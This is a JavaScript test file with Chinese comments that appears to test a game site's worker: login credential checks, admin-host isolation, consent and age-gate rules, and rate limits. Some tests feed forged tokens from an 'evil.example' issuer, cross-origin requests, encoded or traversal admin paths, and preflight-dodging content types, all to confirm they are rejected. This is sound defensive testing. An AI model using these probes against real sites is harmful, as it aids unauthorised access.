  r = await get('/n-tuned');
  assert.deepEqual(tags(r.text).slice(0, 2), ['<script src="/nav.js" data-game="n-tuned" data-title="自訂 &quot;名&quot;" data-nav="top" data-nav-height="40" data-nav-links="keep" data-nav-topbar="keep"></script>',
    '<script src="/sound.js" data-game="n-tuned" data-music="off" data-intensity="0.4" data-auto-ui="off" data-adopt="off" data-sound-button="top-right:44" data-idle="snore:20" data-mute-key="my-mute" data-sfx-map="{&quot;.buy&quot;:&quot;coin&quot;,&quot;#x&lt;y&quot;:&quot;off&quot;}"></script>']);
  assert.notEqual(r.etag, e0, '標籤不同 → ETag 不同');
  r = await get('/n-bad'); assert.deepEqual(tags(r.text).slice(0, 2), ['<script src="/nav.js" data-game="n-bad"></script>', '<script src="/sound.js" data-game="n-bad" data-music="auto" data-mute-key="off"></script>'], '不認得的值一律忽略');
  r = await get('/n-comment'); assert.equal(tags(r.text).filter((t) => t.includes('data-game="n-comment"')).length, 3, '只在註解裡出現：四支照樣插入（這款 start:false 所以三支）\n' + r.text);
  r = await get('/n-own'); assert.deepEqual(tags(r.text).filter((t) => !/data-game="n-own" data-nav="off"/.test(t)), ['<script src="/account.js" data-game="n-own" data-auto="1"></script>'], '自己有 nav.js、sound.js 的標籤：那兩支不插');
  assert.equal((r.text.match(/\/nav\.js/g) || []).length, 1); assert.equal((r.text.match(/\/sound\.js/g) || []).length, 1);
  r = await get('/n-dyn'); assert.deepEqual(tags(r.text), ['<script src="/nav.js" data-game="n-dyn"></script>'], '動態載入 sound.js、account.js：只插 nav.js');
  // hasScript 的邊界
  assert.equal(hasScript('<script src="/account.js"></script>', '/account.js'), true);
  assert.equal(hasScript('<script src="/x/account.js"></script><a href="/account.js">x</a><p>/account.js</p>', '/account.js'), false);
  assert.equal(hasScript('<script src="https://play.suising.com/nav.js"></script>', '/nav.js'), true);
  assert.equal(hasScript('<script>fetch("https://a.b/c");var s=document.createElement("script");s.src=\'/start.js\';</script>', '/start.js'), true, '同一行前面有網址也認得');
  assert.equal(injectHead('<head><!-- /account.js --></head>', '<i>', '/account.js'), '<head>\n<i><!-- /account.js --></head>');
  assert.deepEqual(tagsFor({ slug: 'z', nav: false, sound: false, start: false }, ''), ['<script src="/account.js" data-game="z" data-auto="1"></script>']);
  // CSP：Cloudflare Web Analytics 放行（一般頁面），管理頁不放
  assert.match(r.csp, /script-src [^;]*https:\/\/static\.cloudflareinsights\.com/); assert.match(r.csp, /connect-src [^;]*https:\/\/cloudflareinsights\.com/);
  const hdr = fs.readFileSync(path.join(ROOT, '_headers'), 'utf8'); const adminPart = hdr.slice(hdr.indexOf('\n/admin\n'));
  assert.equal(/cloudflareinsights/.test(adminPart.replace(/^#.*$/gm, '')), false, '管理頁的政策不加 Cloudflare Analytics');
  assert.ok(/\n# ==== 部署者的區段從這裡開始/.test(hdr) && hdr.trimEnd().endsWith('===='), '_headers 最後一行是留給部署者接下去的標記');
  fs.rmSync(root, { recursive: true, force: true }); resetGameListCache();
});

T('驗證順序：aud 不對、過期、沒驗證信箱的憑證在連網抓公鑰之前就被拒絕', async () => {
  const env = newEnv(); await signIn(env, amy);   // 先讓公鑰進快取，再把快取「放到過期」，看下面的請求會不會去抓
  const realNow = Date.now; Date.now = () => realNow() + 2 * 3600 * 1000;
  try {
    const before = google.fetches, exp = Math.floor(Date.now() / 1000) + 600;
    for (const c of [await fakeCredential({ ...amy, exp, aud: 'someone-else' }), await fakeCredential({ ...amy, exp: 5 }), await fakeCredential({ ...amy, exp, email_verified: false }), await fakeCredential({ ...amy, exp, iss: 'https://evil.example' })]) {
      assert.equal((await call(env, 'POST', '/api/login', { body: { credential: c } })).status, 401);
      assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: c })).status, 401);
    }
    assert.equal(google.fetches, before, '一次都沒有去抓 Google 的公鑰');
    assert.equal((await call(env, 'POST', '/api/login', { body: { credential: await fakeCredential({ ...amy, exp }) } })).status, 200); assert.equal(google.fetches, before + 1, '正常的憑證才會去抓');
  } finally { Date.now = realNow; }
});

T('管理：GET /api/admin/users 不寫資料庫；名額計數對不上時用 POST /api/admin/recount 校正', async () => {
  const env = newEnv(); const tok = await adminCred({ sub: '999', email: 'boss@example.com' });
  await signIn(env, amy); await signIn(env, { sub: '222', email: 'bo@example.com' });
  env.DB.raw.exec("UPDATE meta SET v = 7 WHERE k = 'users'");
  const seen = []; const prep = env.DB.prepare; env.DB.prepare = (x) => { seen.push(x); return prep(x); };
  const r = await call(env, 'GET', '/api/admin/users', { bearer: tok });
  assert.equal(r.data.users.length, 2); assert.equal(r.data.counter, 7); assert.equal(r.data.marketingMode, 'notice');
  assert.equal(seen.filter((x) => /^\s*(INSERT|UPDATE|DELETE)/i.test(x)).length, 0, 'GET 沒有任何寫入'); assert.equal(one(env, "SELECT v FROM meta WHERE k='users'").v, 7);
  env.DB.prepare = prep;
  assert.equal((await call(env, 'POST', '/api/admin/recount', { cookie: 'x=1' })).status, 401);
  assert.equal((await call(env, 'POST', '/api/admin/recount', { bearer: await adminCred(amy) })).status, 403);
  const fix = await call(env, 'POST', '/api/admin/recount', { bearer: tok }); assert.equal(fix.data.users, 2); assert.equal(one(env, "SELECT v FROM meta WHERE k='users'").v, 2);
});

T('MARKETING_MODE：預設 notice；optin 模式新帳號是 none、只有勾選的人進名單', async () => {
  const tok = await adminCred({ sub: '999', email: 'boss@example.com' });
  const def = newEnv(); assert.equal((await call(def, 'GET', '/api/me')).data.marketingMode, 'notice'); assert.equal((await call(def, 'GET', '/api/status')).data.marketingMode, 'notice'); assert.equal((await call(def, 'GET', '/api/me')).data.ageGate, false);
  const env = newEnv({ MARKETING_MODE: 'optin' });
  assert.equal((await call(env, 'GET', '/api/me')).data.marketingMode, 'optin');
  const a = await signIn(env, amy, { ver: '4' }); assert.equal(a.me.user.marketing, 'none');
  assert.deepEqual(sql(env, "SELECT action, wording_ver FROM consent_log WHERE user_id='111'").map((x) => x.action + x.wording_ver), ['none4']);
  const b = await signIn(env, { sub: '222', email: 'bo@example.com' }, { marketing: true }); assert.equal(b.me.user.marketing, 'explicit');
  const c = await signIn(env, { sub: '333', email: 'cy@example.com' }); await call(env, 'POST', '/api/marketing', { cookie: c.cookie, body: { state: 'off', ver: '4' } });
  env.DB.raw.prepare("INSERT INTO users (id,email,created_at,unsub_token,marketing) VALUES ('old','legacy-notice@example.com',1,'tt','notice')").run();   // 之前在 notice 模式註冊的人
  assert.equal((await signIn(env, amy)).me.user.marketing, 'none', '再登入（沒勾）還是 none');
  assert.equal((await call(env, 'POST', '/api/reward/duvet', { cookie: a.cookie })).data.error, 'no_consent');
  for (const list of ['explicit', 'contact']) {
    const t = (await call(env, 'GET', '/api/admin/export?list=' + list, { bearer: tok })).text;
    assert.ok(t.includes('bo@example.com')); for (const e of ['amy@', 'cy@', 'legacy-notice@']) assert.equal(t.includes(e), false, list + ' 不該有 ' + e);
  }
  assert.match((await call(env, 'GET', '/api/admin/export?list=all', { bearer: tok })).text, /未同意/);
  assert.equal((await call(env, 'POST', '/api/marketing', { cookie: a.cookie, body: { state: 'explicit', ver: '4' } })).data.marketing, 'explicit', '面板打開 → explicit');
  assert.deepEqual((await call(env, 'POST', '/api/reward/duvet', { cookie: a.cookie })).data, { ok: true, reward: 'duvet' });
  // notice 模式的名單：contact = explicit + notice，沒有 none / off
  const n = newEnv(); await signIn(n, amy); await signIn(n, { sub: '222', email: 'bo@example.com' }, { marketing: true });
  n.DB.raw.prepare("INSERT INTO users (id,email,created_at,unsub_token,marketing) VALUES ('nn','none-user@example.com',1,'tt','none')").run();
  const ct = (await call(n, 'GET', '/api/admin/export?list=contact', { bearer: tok })).text; assert.ok(ct.includes('amy@') && ct.includes('bo@') && !ct.includes('none-user@'));
});

T('AGE_GATE：關閉（預設）時不收也不存年齡；打開時 13–17 歲不能被開啟通知、不能領禮物、不進任何名單', async () => {
  const tok = await adminCred({ sub: '999', email: 'boss@example.com' });
  const off = newEnv();
  const o = await signIn(off, amy, { ageBand: 'teen', marketing: true });   // 關閉時送了也沒用
  assert.equal(o.me.user.teen, false); assert.equal(o.me.user.marketing, 'explicit'); assert.equal(one(off, 'SELECT teen FROM users').teen, 0);
  const env = newEnv({ AGE_GATE: 'on' });
  assert.equal((await call(env, 'GET', '/api/me')).data.ageGate, true); assert.equal((await call(env, 'GET', '/api/status')).data.ageGate, true);
  for (const band of [undefined, 'child', 2010, 'TEEN']) { const r = await call(env, 'POST', '/api/login', { body: { credential: await fakeCredential(amy), ageBand: band } }); assert.equal(r.status, 400); assert.equal(r.data.error, 'age_required'); }
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 0); assert.equal(one(env, 'SELECT COUNT(*) n FROM login_tokens').n, 0, '沒有年齡分類：不驗證、不寫入');
  // 13–17：就算請求裡硬塞 marketing:true 也是 none
  const t = await signIn(env, { sub: 'teen1', email: 'teen1@example.com' }, { ageBand: 'teen', marketing: true });
  assert.equal(t.me.user.teen, true); assert.equal(t.me.user.marketing, 'none');
  assert.deepEqual({ ...one(env, "SELECT teen, marketing FROM users WHERE id='teen1'") }, { teen: 1, marketing: 'none' });
  assert.equal(JSON.stringify(sql(env, 'SELECT * FROM users')).match(/20\d\d-|birth|year/i), null, '不存出生年');
  let r = await call(env, 'POST', '/api/marketing', { cookie: t.cookie, body: { state: 'explicit', ver: '4' } }); assert.equal(r.status, 403); assert.equal(r.data.error, 'teen');
  assert.equal((await call(env, 'POST', '/api/reward/duvet', { cookie: t.cookie })).data.error, 'no_consent');
  env.DB.raw.exec("UPDATE users SET marketing = 'explicit' WHERE id = 'teen1'");   // 就算資料被改成 explicit（不該發生），名單和禮物仍然排除
  assert.equal((await call(env, 'POST', '/api/reward/duvet', { cookie: t.cookie })).data.ok, false); assert.equal(one(env, 'SELECT COUNT(*) n FROM rewards').n, 0);
  env.DB.raw.exec("UPDATE users SET marketing = 'none' WHERE id = 'teen1'");
  const again = await signIn(env, { sub: 'teen1', email: 'teen1@example.com' }, { ageBand: 'adult', marketing: true });   // 之後改選成年也不會解除
  assert.equal(again.me.user.teen, true); assert.equal(again.me.user.marketing, 'none');
  // 18 以上：照常；之後有一次選了 13–17 → 轉成 teen，明確同意被收回並留紀錄
  const a = await signIn(env, { sub: 'ad1', email: 'ad1@example.com' }, { ageBand: 'adult', marketing: true }); assert.equal(a.me.user.marketing, 'explicit'); assert.equal(a.me.user.teen, false);
  const n = await signIn(env, { sub: 'ad2', email: 'ad2@example.com' }, { ageBand: 'adult' }); assert.equal(n.me.user.marketing, 'notice');
  for (const list of ['explicit', 'contact']) { const x = (await call(env, 'GET', '/api/admin/export?list=' + list, { bearer: tok })).text; assert.ok(x.includes('ad1@')); assert.equal(x.includes('teen1@'), false, list); }
  const flip = await signIn(env, { sub: 'ad1', email: 'ad1@example.com' }, { ageBand: 'teen' });
  assert.equal(flip.me.user.teen, true); assert.equal(flip.me.user.marketing, 'none');
  assert.deepEqual(sql(env, "SELECT action FROM consent_log WHERE user_id='ad1' ORDER BY id").map((x) => x.action), ['grant', 'teen']);
  assert.equal((await call(env, 'GET', '/api/admin/export?list=explicit', { bearer: tok })).text.includes('ad1@'), false);
  assert.match((await call(env, 'GET', '/api/admin/export?list=all', { bearer: tok })).text, /13–17 歲/);
  assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: tok })).data.users.find((u) => u.email === 'teen1@example.com').teen, true);
});

/* ================= 安全檢查（2027-01）加的測試 ================= */
const boss0 = { sub: '999', email: 'boss@example.com', given_name: '老闆' };
const nowSec = () => Math.floor(Date.now() / 1000);

T('管理主機：玩家登入的憑證不能當管理憑證；管理憑證在遊戲主機上沒用；設定少一項就整個關閉', async () => {
  const env = newEnv(); await signIn(env, amy);
  // 1. 發給玩家登入用戶端（aud = GOOGLE_CLIENT_ID）的憑證，就算是管理者本人的，也不能用在管理 API
  const playerTok = await fakeCredential({ ...boss0, iat: nowSec() });
  assert.equal((await call(env, 'POST', '/api/login', { body: { credential: playerTok } })).status, 200, '這張憑證本身是有效的玩家登入憑證');
  for (const p of ['/api/admin/users', '/api/admin/export?list=all']) assert.equal((await call(env, 'GET', p, { bearer: playerTok })).status, 401, p + '：玩家憑證在管理主機上 401');
  assert.equal((await call(env, 'POST', '/api/admin/remove', { bearer: playerTok, body: { id: '111' } })).status, 401);
  assert.equal((await call(env, 'POST', '/api/admin/remove', { bearer: await fakeCredential({ ...boss0, iat: nowSec() }), body: { id: '111' } })).status, 401);
  // 2. 真的管理憑證，打到遊戲主機：404（那裡根本沒有管理 API），資料沒動
  const tok = await adminCred(boss0);
  for (const p of ['/api/admin/users', '/api/admin/export?list=all', '/api/admin/config', '/api/admin/', '/api/admin', '/api/Admin/users', '/api/%61dmin/users', '/api//admin/users']) {
    const r = await call(env, 'GET', p, { bearer: tok, at: ORIGIN }); assert.equal(r.status, 404, p + '：遊戲主機上 404'); assert.equal(/amy@/.test(r.text), false);
  }
  assert.equal((await call(env, 'POST', '/api/admin/remove', { bearer: tok, body: { id: '111' }, at: ORIGIN })).status, 404);
  assert.equal((await call(env, 'POST', '/api/admin/recount', { bearer: tok, at: ORIGIN })).status, 404);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 2);
  for (const p of ['/admin', '/admin/', '/admin/index.html', '/admin/admin.js', '/Admin', '/%61dmin', '//admin', '/admin/%2e%2e/admin']) assert.equal((await worker.fetch(new Request(ORIGIN + p), env)).status, 404, p + '：遊戲主機上沒有管理頁');
  // 3. 管理主機上才行
  const ok = await call(env, 'GET', '/api/admin/users', { bearer: tok }); assert.equal(ok.status, 200); assert.equal(ok.data.users.length, 2);
  // 4. 設定少任何一項（或管理用的用戶端 ID 和玩家的一樣）＝關閉：管理主機上也是 404，玩家那邊照常
  for (const vars of [{ ADMIN_HOST: '' }, { ADMIN_CLIENT_ID: '' }, { ADMIN_EMAILS: '' }, { ADMIN_CLIENT_ID: 'test-client' }, { ADMIN_HOST: 'https://admin.localhost' }, { ADMIN_HOST: undefined, ADMIN_CLIENT_ID: undefined }]) {
    const off = newEnv(vars); await signIn(off, amy);
    for (const t of [await adminCred(boss0), await fakeCredential({ ...boss0, iat: nowSec() })]) for (const at of [ORIGIN, ADMIN_ORIGIN]) {
      assert.equal((await call(off, 'GET', '/api/admin/users', { bearer: t, at })).status, 404, JSON.stringify(vars) + ' ' + at);
      assert.equal((await call(off, 'POST', '/api/admin/remove', { bearer: t, body: { id: '111' }, at })).status, 404);
    }
    assert.equal((await call(off, 'GET', '/api/admin/config')).status, 404);
    assert.equal((await worker.fetch(new Request(ADMIN_ORIGIN + '/admin'), off)).status, 404); assert.equal((await worker.fetch(new Request(ORIGIN + '/admin'), off)).status, 404);
    assert.equal(one(off, 'SELECT COUNT(*) n FROM users').n, 1); assert.equal((await call(off, 'GET', '/api/status')).status, 200);
  }
});

T('管理主機：憑證要是 10 分鐘內簽發的；沒有 iat、太舊、來源不對都不收', async () => {
  const env = newEnv(); await signIn(env, amy);
  assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: await adminCred(boss0, {}) })).status, 200);
  assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: await adminCred({ ...boss0, iat: nowSec() - 590 }) })).status, 200);
  const stale = await call(env, 'GET', '/api/admin/users', { bearer: await adminCred({ ...boss0, iat: nowSec() - 601 }) });
  assert.equal(stale.status, 401); assert.equal(stale.data.error, 'stale_credential');
  assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: await fakeCredential({ ...boss0, aud: 'admin-client' }) })).status, 401, '沒有 iat');
  assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: await adminCred({ ...boss0, iat: String(nowSec()) }) })).status, 401, 'iat 不是數字');
  assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: await adminCred({ ...boss0, iat: nowSec() + 3600 }) })).status, 401, 'iat 在未來');
  // 同一張憑證：剛簽發時可以用，10 分鐘後同一張就不行了（被拿走的憑證最多用 10 分鐘）
  const tok = await adminCred(boss0), realNow = Date.now;
  assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: tok })).status, 200);
  try { Date.now = () => realNow() + 10 * 60 * 1000 + 2000; assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: tok })).status, 401); } finally { Date.now = realNow; }
  // POST 還是要同源：從遊戲主機的頁面打過來（Origin 不同）403
  assert.equal((await call(env, 'POST', '/api/admin/remove', { bearer: tok, body: { id: '111' }, headers: { origin: ORIGIN } })).status, 403);
  assert.equal((await call(env, 'POST', '/api/admin/remove', { bearer: tok, body: { id: '111' }, headers: { origin: 'https://evil.example' } })).status, 403);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 1);
});

T('管理主機：只有管理頁和 /api/admin/*，其他一律 404；標頭由 worker 自己設（嚴格 CSP、no-store），不靠 _headers', async () => {
  const env = newEnv(); await signIn(env, amy, { marketing: true });
  const t = one(env, 'SELECT unsub_token FROM users').unsub_token;
  const get = (p, e = env, init = {}) => worker.fetch(new Request(ADMIN_ORIGIN + p, init), e);
  // 沒有遊戲頁、沒有首頁、沒有玩家的 API、沒有共用程式
  for (const p of ['/duvet', '/duvet-coin', '/privacy', '/index.html', '/account.js', '/nav.js', '/games.json', '/icons/duvet.svg', '/sound-test.html', '/admin/other.js', '/admin/index.html/', '/ws/room1',
    '/api/me', '/api/status', '/api/me/export', '/api/save/duvet', '/api/unsub?t=' + t, '/api/nope']) {
    const r = await get(p); assert.equal(r.status, 404, p + '：管理主機上 404'); assert.equal(r.headers.get('cache-control'), 'no-store', p);
  }
  for (const p of ['/api/login', '/api/logout', '/api/save/duvet', '/api/marketing', '/api/delete', '/api/unsub?t=' + t]) assert.equal((await call(env, 'POST', p, { at: ADMIN_ORIGIN, body: { credential: await fakeCredential(boss0) } })).status, 404, 'POST ' + p);
  assert.equal(one(env, 'SELECT marketing FROM users').marketing, 'explicit', '管理主機上的取消連結沒有作用（那是遊樂場主機的事）');
  assert.equal((await get('/admin', env, { method: 'POST' })).status, 404);
  const home = await get('/'); assert.equal(home.status, 302); assert.equal(home.headers.get('location'), '/admin');
  // 管理頁：內容就是 public/admin/index.html，沒有被插入 account.js；標頭是 worker 自己的
  const hdr = fs.readFileSync(path.join(ROOT, '_headers'), 'utf8');
  const adminRule = hdr.slice(hdr.indexOf('\n/admin\n')).split('\n').find((l) => /^\s+Content-Security-Policy:/.test(l)).replace(/^\s+Content-Security-Policy:\s*/, '').trim();
  const noRules = fs.mkdtempSync(path.join(os.tmpdir(), 'sa-admin-')); fs.cpSync(ROOT, noRules, { recursive: true }); fs.rmSync(path.join(noRules, '_headers'));
  for (const e of [env, makeEnv(noRules, ADMIN_VARS)]) for (const p of ['/admin', '/admin/', '/admin/admin.js']) {
    const r = await get(p, e), text = await r.text(); assert.equal(r.status, 200, p);
    assert.equal(text, fs.readFileSync(path.join(ROOT, p === '/admin/admin.js' ? 'admin/admin.js' : 'admin/index.html'), 'utf8'), p + '：原樣送出');
    assert.equal(r.headers.get('content-security-policy'), adminRule, p + '：CSP 和 _headers 的 /admin 規則一字不差（不論 _headers 有沒有套用）');
    assert.equal(r.headers.get('content-security-policy').includes("'unsafe-inline' https://accounts"), false); assert.equal(/script-src[^;]*unsafe-inline|jsdelivr|cloudflareinsights/.test(r.headers.get('content-security-policy')), false);
    assert.equal(r.headers.get('cache-control'), 'no-store'); assert.equal(r.headers.get('x-content-type-options'), 'nosniff'); assert.equal(r.headers.get('x-frame-options'), 'DENY');
    assert.equal(r.headers.get('referrer-policy'), 'no-referrer'); assert.match(r.headers.get('x-robots-tag'), /noindex/); assert.equal(r.headers.get('strict-transport-security'), 'max-age=31536000');
    assert.match(r.headers.get('content-type'), p.endsWith('.js') ? /javascript/ : /text\/html/); assert.equal(r.headers.get('etag'), null);
  }
  fs.rmSync(noRules, { recursive: true, force: true });
  const page = fs.readFileSync(path.join(ROOT, 'admin/index.html'), 'utf8'), js = fs.readFileSync(path.join(ROOT, 'admin/admin.js'), 'utf8').replace(/\/\*[\s\S]*?\*\//g, '').replace(/(^|\s)\/\/[^\n]*/g, '$1');   // 註解不算
  assert.equal(/account\.js|data-sa-slot/.test(page), false, '管理頁不載入遊樂場的 account.js'); assert.equal(/<script(?![^>]*\ssrc=)/.test(page), false, '管理頁沒有寫在頁面裡的 script');
  assert.equal(/googleusercontent\.com|\/api\/status|\/api\/me|localStorage|sessionStorage|document\.cookie/.test(js), false, 'admin.js：不寫死用戶端 ID、不用玩家的 API、憑證不落地');
  // 用戶端 ID 由管理主機告訴頁面：是管理專用的那一個，不是玩家登入的
  const cfg = await call(env, 'GET', '/api/admin/config'); assert.equal(cfg.status, 200); assert.equal(cfg.data.clientId, 'admin-client'); assert.equal(cfg.data.maxAgeSec, 600);
  assert.equal(cfg.headers.get('cache-control'), 'no-store'); assert.equal(cfg.headers.get('content-security-policy'), adminRule); assert.equal(cfg.headers.get('access-control-allow-origin'), null);
  assert.equal((await call(env, 'GET', '/api/status')).data.clientId, 'test-client', '遊戲主機給的是玩家登入的用戶端 ID'); assert.equal(JSON.stringify((await call(env, 'GET', '/api/status')).data).includes('admin-client'), false);
  // 名單裡的取消連結指向遊樂場（SITE_ORIGIN），不是管理主機
  const csv = (await call(env, 'GET', '/api/admin/export?list=explicit', { bearer: await adminCred(boss0) })).text;
  assert.ok(csv.includes(ORIGIN + '/api/unsub?t=' + t)); assert.equal(csv.includes('admin.localhost'), false);
  const prod = newEnv({ SITE_ORIGIN: '' }); await signIn(prod, amy, { marketing: true });
  assert.ok((await call(prod, 'GET', '/api/admin/export?list=explicit', { bearer: await adminCred(boss0) })).text.includes('https://play.suising.com/api/unsub?t='));
  // 壞掉的請求也不會漏出錯誤細節
  const broken = newEnv(); broken.DB.prepare = () => { throw new Error('D1_ERROR: near "SELECT": secret detail'); };
  const lg = console.error; console.error = () => {};
  try { const r = await call(broken, 'GET', '/api/admin/users', { bearer: await adminCred(boss0) }); assert.equal(r.status, 500); assert.equal(/D1_ERROR|secret|SELECT|stack/i.test(r.text), false); assert.equal(r.headers.get('cache-control'), 'no-store'); } finally { console.error = lg; }
});

T('登入憑證：nbf／iat 在未來的不收（容許 5 分鐘）、exp 要是數字', async () => {
  const env = newEnv(); const n = nowSec();
  const login = async (claims) => (await call(env, 'POST', '/api/login', { body: { credential: await fakeCredential({ ...amy, ...claims }) } })).status;
  assert.equal(await login({ nbf: n + 3600 }), 401, 'nbf 一小時後才生效'); assert.equal(await login({ iat: n + 3600 }), 401, 'iat 在一小時後');
  assert.equal(await login({ exp: String(n + 600) }), 401, 'exp 是字串'); assert.equal(await login({ nbf: 'soon' }), 401); assert.equal(await login({ sub: 111 }), 401, 'sub 不是字串'); assert.equal(await login({ email: ['amy@example.com'] }), 401);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 0);
  assert.equal(await login({ nbf: n + 200, iat: n + 200 }), 200, '時鐘差 5 分鐘以內可以'); assert.equal(await login({ nbf: n - 30, iat: n - 30 }), 200); assert.equal(await login({}), 200, '沒有 nbf／iat 的照舊');
});

T('POST 只收 application/json：text/plain; x=application/json 這種不用預檢的型別 415', async () => {
  const env = newEnv();
  for (const ct of ['text/plain; x=application/json', 'text/plain;application/json', 'application/x-www-form-urlencoded; application/json', 'multipart/form-data; boundary=application/json', 'application/jsonp', 'xapplication/json', '']) {
    assert.equal((await call(env, 'POST', '/api/login', { headers: { 'content-type': ct || null }, body: { credential: await fakeCredential(amy) } })).status, 415, JSON.stringify(ct));
  }
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 0);
  for (const ct of ['application/json', 'application/json; charset=utf-8', 'Application/JSON;charset=UTF-8', ' application/json ']) assert.equal((await call(env, 'POST', '/api/login', { headers: { 'content-type': ct }, body: { credential: await fakeCredential(amy) } })).status, 200, ct);
});

T('還原上一份也算進每日寫入上限（以前可以無限次寫資料庫）', async () => {
  const env = newEnv(); const { cookie } = await signIn(env, amy);
  await save(env, cookie, 'duvet', { base: 0, data: { a: 1 } }); await save(env, cookie, 'duvet', { base: 1, force: true, data: { a: 2 } });
  const restore = () => call(env, 'POST', '/api/save/duvet/restore', { cookie });
  const r1 = await restore(); assert.equal(r1.status, 200); assert.deepEqual(r1.data.save.data, { a: 1 }); assert.equal(one(env, 'SELECT day_n FROM saves').day_n, 3, '還原有算一次');
  rateLimitDebug().clear(); env.DB.raw.exec('UPDATE saves SET day_n = 999');
  assert.equal((await restore()).status, 200); assert.equal(one(env, 'SELECT day_n FROM saves').day_n, 1000);
  const rev = one(env, 'SELECT rev FROM saves').rev;
  for (let i = 0; i < 5; i++) { const r = await restore(); assert.equal(r.status, 429); assert.equal(r.data.error, 'daily_limit'); assert.ok(r.data.retryAfter > 0); }
  assert.equal(one(env, 'SELECT rev FROM saves').rev, rev, '超過上限：資料庫沒有再被寫');
  assert.equal((await save(env, cookie, 'duvet', { base: rev, data: { a: 3 } })).status, 429, '存檔和還原共用同一個上限');
  env.DB.raw.exec('UPDATE saves SET day = day - 1'); assert.equal((await restore()).status, 200, '隔天恢復'); assert.equal(one(env, 'SELECT day_n FROM saves').day_n, 1);
  assert.equal((await call(env, 'POST', '/api/save/d-sort/restore', { cookie })).status, 404, '沒有上一份：照舊 404');
});

T('行銷狀態 24 小時內最多改 20 次（同意紀錄不會無限長）；關閉永遠可以', async () => {
  const env = newEnv(); const { cookie } = await signIn(env, amy);
  const set = (state) => call(env, 'POST', '/api/marketing', { cookie, body: { state, ver: '4' } });
  let ok = 0, limited = 0;
  for (let i = 0; i < 60; i++) { rateLimitDebug().clear(); const r = await set(i % 2 ? 'off' : 'explicit'); if (r.status === 200) ok++; else { assert.equal(r.status, 429); assert.equal(r.data.error, 'too_many_changes'); limited++; } }
  const rows = one(env, 'SELECT COUNT(*) n FROM consent_log').n;
  assert.ok(rows <= 22, '同意紀錄停在上限附近：' + rows); assert.ok(limited >= 19, '超過之後被擋：' + limited);
  await set('off'); assert.equal(one(env, 'SELECT marketing FROM users').marketing, 'off', '「關閉」不會被擋');
  assert.equal((await set('explicit')).status, 429); assert.equal(one(env, 'SELECT marketing FROM users').marketing, 'off');
  env.DB.raw.exec('UPDATE consent_log SET at = at - 90000000'); assert.equal((await set('explicit')).status, 200, '過了一天可以再改'); assert.equal(one(env, 'SELECT marketing FROM users').marketing, 'explicit');
});

T('登出：登入狀態已經失效也會把 cookie 清掉；其他 /api/* 和 POST 也有流量上限', async () => {
  const env = newEnv(); const dbg = rateLimitDebug(); dbg.clear();
  const a = await signIn(env, amy); await call(env, 'POST', '/api/logout', { cookie: a.cookie });
  const again = await call(env, 'POST', '/api/logout', { cookie: a.cookie });
  assert.equal(again.status, 200); assert.match(again.setCookie, /^__Host-sp_session=x; Path=\/; Max-Age=0; HttpOnly; Secure; SameSite=Lax$/);
  assert.equal((await call(env, 'POST', '/api/logout', { cookie: '__Host-sp_session=' + 'ab'.repeat(32) })).status, 200); assert.equal((await call(env, 'POST', '/api/logout', { headers: { origin: 'https://evil.example' } })).status, 403);
  assert.equal((await call(env, 'POST', '/api/delete', { cookie: a.cookie })).status, 401, '其他動作照舊 401');
  // 每個 IP：亂帶 cookie 打 /api/save/*（每次都要查一次資料庫）最多 600 次／分
  dbg.clear(); const ip = { 'cf-connecting-ip': '203.0.113.9' }; let st = 0, n = 0;
  for (let i = 0; i < 640; i++) { st = (await call(env, 'GET', '/api/save/duvet', { headers: ip, cookie: '__Host-sp_session=' + String(i).padStart(64, '0') })).status; if (st === 401) n++; }
  assert.equal(n, 600); assert.equal(st, 429);
  assert.equal((await call(env, 'GET', '/api/save/duvet', { headers: { 'cf-connecting-ip': '203.0.113.10' } })).status, 401, '別的 IP 不受影響');
  // 每個登入狀態：每分鐘最多 90 次 POST
  dbg.clear(); const b = await signIn(env, amy); n = 0;
  for (let i = 0; i < 100; i++) { const r = await call(env, 'POST', '/api/reward/duvet', { cookie: b.cookie }); if (r.status === 429 && r.data.error === 'rate_limited') n++; }
  assert.equal(n, 10); dbg.clear();
});

let pass = 0; const failed = [];
for (const [name, f] of tests) {
  try { await f(); pass++; console.log('  ok   ' + name); } catch (e) { failed.push(name); console.log('  FAIL ' + name + '\n       ' + String(e && e.stack || e).split('\n').slice(0, 4).join('\n       ')); }
}
console.log('\nAPI: ' + pass + ' / ' + tests.length + ' passed' + (failed.length ? '，失敗：' + failed.join('；') : ''));
process.exit(failed.length ? 1 : 0);
